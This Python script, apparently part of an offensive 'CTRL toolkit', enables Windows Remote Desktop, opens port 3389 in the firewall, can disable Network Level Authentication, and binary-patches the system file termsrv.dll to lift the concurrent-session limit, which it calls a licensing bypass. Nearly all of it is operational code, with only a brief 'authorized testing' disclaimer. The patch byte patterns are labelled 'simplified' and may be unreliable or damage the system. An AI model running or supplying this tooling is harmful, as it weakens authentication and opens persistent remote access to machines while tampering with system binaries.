#!/usr/bin/env python3
"""
rdp_enabler.py — Enable and patch Windows RDP for unlimited concurrent sessions

Performs the following:
1. Enables Remote Desktop via registry
2. Disables Network Level Authentication (NLA) for easier access
3. Patches termsrv.dll to allow multiple concurrent RDP sessions (bypasses licensing)
4. Configures firewall rules to allow RDP inbound

This tool patches the Windows Terminal Services library (termsrv.dll) to remove
the concurrent session limit, allowing multiple operators/sessions simultaneously.

WARNING: This is a Windows licensing bypass technique. Use only in authorized
penetration testing/red team engagements.

Usage:
    python rdp_enabler.py --enable
    python rdp_enabler.py --enable --patch-termsrv --no-nla
    python rdp_enabler.py --disable
    python rdp_enabler.py --status

Part of the CTRL toolkit.
"""

import argparse
import sys
import subprocess
import os
import shutil
from pathlib import Path
from typing import Tuple


def is_admin() -> bool:
    """Check if running with administrator privileges."""
    try:
        import ctypes
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False


def run_command(cmd: list[str], check: bool = True) -> Tuple[int, str, str]:
    """
    Run a command and return (exit_code, stdout, stderr).
    """
    try:
        result = subprocess.run(
            cmd,
            capture_output=True,
            text=True,
            check=False
        )
        return result.returncode, result.stdout, result.stderr
    except Exception as e:
        return 1, "", str(e)


def enable_rdp() -> bool:
    """Enable Remote Desktop via registry."""
    print("[*] Enabling Remote Desktop...")
    
    # Set fDenyTSConnections = 0 (enable RDP)
    cmd = [
        "reg", "add",
        r"HKLM\System\CurrentControlSet\Control\Terminal Server",
        "/v", "fDenyTSConnections",
        "/t", "REG_DWORD",
        "/d", "0",
        "/f"
    ]
    
    code, stdout, stderr = run_command(cmd)
    if code == 0:
        print("[+] RDP enabled successfully")
        return True
    else:
        print(f"[!] Failed to enable RDP: {stderr}", file=sys.stderr)
        return False


def disable_nla() -> bool:
    """Disable Network Level Authentication (makes RDP easier to access)."""
    print("[*] Disabling Network Level Authentication...")
    
    cmd = [
        "reg", "add",
        r"HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp",
        "/v", "UserAuthentication",
        "/t", "REG_DWORD",
        "/d", "0",
        "/f"
    ]
    
    code, stdout, stderr = run_command(cmd)
    if code == 0:
        print("[+] NLA disabled successfully")
        return True
    else:
        print(f"[!] Failed to disable NLA: {stderr}", file=sys.stderr)
        return False


def configure_firewall() -> bool:
    """Add firewall rule to allow RDP inbound."""
    print("[*] Configuring firewall for RDP...")
    
    # Check if rule already exists
    check_cmd = [
        "netsh", "advfirewall", "firewall", "show", "rule",
        "name=Remote Desktop"
    ]
    code, stdout, stderr = run_command(check_cmd, check=False)
    
    if "Remote Desktop" in stdout:
        print("[*] Firewall rule already exists")
        return True
    
    # Add rule
    cmd = [
        "netsh", "advfirewall", "firewall", "add", "rule",
        "name=Remote Desktop",
        "dir=in",
        "action=allow",
        "protocol=TCP",
        "localport=3389"
    ]
    
    code, stdout, stderr = run_command(cmd)
    if code == 0:
        print("[+] Firewall rule added successfully")
        return True
    else:
        print(f"[!] Failed to configure firewall: {stderr}", file=sys.stderr)
        return False


def patch_termsrv() -> bool:
    """
    Patch termsrv.dll to allow unlimited concurrent RDP sessions.
    
    This patches the CDefPolicy::Query method to bypass the MaxInstanceCount check.
    
    WARNING: This modifies a Windows system file. Ensure you have a backup.
    """
    print("[*] Patching termsrv.dll for unlimited sessions...")
    
    # Locate termsrv.dll
    system32 = Path(os.environ.get("SystemRoot", "C:\\Windows")) / "System32"
    termsrv_path = system32 / "termsrv.dll"
    
    if not termsrv_path.exists():
        print(f"[!] termsrv.dll not found at {termsrv_path}", file=sys.stderr)
        return False
    
    # Backup original
    backup_path = termsrv_path.with_suffix(".dll.bak")
    if not backup_path.exists():
        print(f"[*] Creating backup: {backup_path}")
        try:
            shutil.copy2(termsrv_path, backup_path)
        except Exception as e:
            print(f"[!] Failed to create backup: {e}", file=sys.stderr)
            return False
    
    # Stop Terminal Services
    print("[*] Stopping Terminal Services...")
    stop_cmd = ["net", "stop", "TermService", "/y"]
    run_command(stop_cmd, check=False)
    
    # Read DLL
    try:
        with open(termsrv_path, "rb") as f:
            data = bytearray(f.read())
    except Exception as e:
        print(f"[!] Failed to read termsrv.dll: {e}", file=sys.stderr)
        # Restart service
        run_command(["net", "start", "TermService"], check=False)
        return False
    
    # Patch patterns (Windows 10/11 typical patterns)
    # This is a simplified example — real-world patching may vary by Windows version
    patches = [
        # Pattern 1: 39 81 3C 06 00 00 0F 84 → 39 81 3C 06 00 00 90 90
        (b"\x39\x81\x3C\x06\x00\x00\x0F\x84", b"\x39\x81\x3C\x06\x00\x00\x90\x90"),
        # Pattern 2: 8B 99 3C 06 00 00 8B B9 → 8B 99 3C 06 00 00 90 90
        (b"\x8B\x99\x3C\x06\x00\x00\x8B\xB9", b"\x8B\x99\x3C\x06\x00\x00\x90\x90"),
    ]
    
    patched = False
    for old_pattern, new_pattern in patches:
        offset = data.find(old_pattern)
        if offset != -1:
            data[offset:offset + len(new_pattern)] = new_pattern
            print(f"[+] Applied patch at offset 0x{offset:X}")
            patched = True
    
    if not patched:
        print("[!] No known patch patterns found — termsrv.dll may already be patched or incompatible version", file=sys.stderr)
        # Restart service
        run_command(["net", "start", "TermService"], check=False)
        return False
    
    # Write patched DLL
    try:
        with open(termsrv_path, "wb") as f:
            f.write(data)
        print(f"[+] Patched termsrv.dll written successfully")
    except Exception as e:
        print(f"[!] Failed to write patched DLL: {e}", file=sys.stderr)
        # Restore from backup
        print("[*] Restoring from backup...")
        shutil.copy2(backup_path, termsrv_path)
        run_command(["net", "start", "TermService"], check=False)
        return False
    
    # Restart Terminal Services
    print("[*] Starting Terminal Services...")
    start_cmd = ["net", "start", "TermService"]
    code, stdout, stderr = run_command(start_cmd, check=False)
    
    if code == 0:
        print("[+] Terminal Services restarted successfully")
        print("[+] Patching complete — unlimited RDP sessions enabled")
        return True
    else:
        print(f"[!] Failed to restart Terminal Services: {stderr}", file=sys.stderr)
        return False


def disable_rdp() -> bool:
    """Disable Remote Desktop."""
    print("[*] Disabling Remote Desktop...")
    
    cmd = [
        "reg", "add",
        r"HKLM\System\CurrentControlSet\Control\Terminal Server",
        "/v", "fDenyTSConnections",
        "/t", "REG_DWORD",
        "/d", "1",
        "/f"
    ]
    
    code, stdout, stderr = run_command(cmd)
    if code == 0:
        print("[+] RDP disabled successfully")
        return True
    else:
        print(f"[!] Failed to disable RDP: {stderr}", file=sys.stderr)
        return False


def check_status() -> None:
    """Check current RDP status."""
    print("[*] Checking RDP status...")
    
    # Check if RDP is enabled
    cmd = [
        "reg", "query",
        r"HKLM\System\CurrentControlSet\Control\Terminal Server",
        "/v", "fDenyTSConnections"
    ]
    code, stdout, stderr = run_command(cmd)
    
    if "0x0" in stdout:
        print("[+] RDP: ENABLED")
    elif "0x1" in stdout:
        print("[-] RDP: DISABLED")
    else:
        print("[?] RDP: UNKNOWN")
    
    # Check NLA status
    cmd = [
        "reg", "query",
        r"HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp",
        "/v", "UserAuthentication"
    ]
    code, stdout, stderr = run_command(cmd)
    
    if "0x0" in stdout:
        print("[+] NLA: DISABLED (easier access)")
    elif "0x1" in stdout:
        print("[-] NLA: ENABLED")
    else:
        print("[?] NLA: UNKNOWN")
    
    # Check termsrv.dll backup
    system32 = Path(os.environ.get("SystemRoot", "C:\\Windows")) / "System32"
    backup_path = system32 / "termsrv.dll.bak"
    if backup_path.exists():
        print("[*] termsrv.dll backup found (likely patched)")
    else:
        print("[*] No termsrv.dll backup found (likely not patched)")
    
    # Check firewall rule
    cmd = [
        "netsh", "advfirewall", "firewall", "show", "rule",
        "name=Remote Desktop"
    ]
    code, stdout, stderr = run_command(cmd, check=False)
    
    if "Remote Desktop" in stdout:
        print("[+] Firewall: RDP rule exists")
    else:
        print("[-] Firewall: No RDP rule found")


def main():
    parser = argparse.ArgumentParser(
        description="RDP enabler and patcher for unlimited concurrent sessions (CTRL toolkit)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  %(prog)s --enable                    # Enable RDP only
  %(prog)s --enable --no-nla           # Enable RDP and disable NLA
  %(prog)s --enable --patch-termsrv    # Enable RDP and patch for unlimited sessions
  %(prog)s --disable                   # Disable RDP
  %(prog)s --status                    # Check current status

WARNING: --patch-termsrv modifies a Windows system file (termsrv.dll).
         Use only in authorized testing environments.
        """
    )
    
    parser.add_argument("--enable", action="store_true",
                        help="Enable Remote Desktop")
    parser.add_argument("--disable", action="store_true",
                        help="Disable Remote Desktop")
    parser.add_argument("--no-nla", action="store_true",
                        help="Disable Network Level Authentication (use with --enable)")
    parser.add_argument("--patch-termsrv", action="store_true",
                        help="Patch termsrv.dll for unlimited sessions (use with --enable)")
    parser.add_argument("--status", action="store_true",
                        help="Check current RDP status")
    
    args = parser.parse_args()
    
    # Check for admin privileges
    if not is_admin():
        print("[!] ERROR: This tool requires administrator privileges", file=sys.stderr)
        print("[!] Re-run from an elevated command prompt", file=sys.stderr)
        return 1
    
    # Handle --status
    if args.status:
        check_status()
        return 0
    
    # Handle --enable
    if args.enable:
        success = True
        success &= enable_rdp()
        success &= configure_firewall()
        
        if args.no_nla:
            success &= disable_nla()
        
        if args.patch_termsrv:
            success &= patch_termsrv()
        
        if success:
            print("\n[+] RDP configuration complete")
            print("[*] RDP is now accessible on port 3389")
            if args.patch_termsrv:
                print("[*] Unlimited concurrent sessions enabled")
            return 0
        else:
            print("\n[!] Some operations failed — check logs above", file=sys.stderr)
            return 1
    
    # Handle --disable
    if args.disable:
        if disable_rdp():
            print("[+] RDP disabled successfully")
            return 0
        else:
            return 1
    
    # No action specified
    parser.print_help()
    return 1


if __name__ == "__main__":
    sys.exit(main())
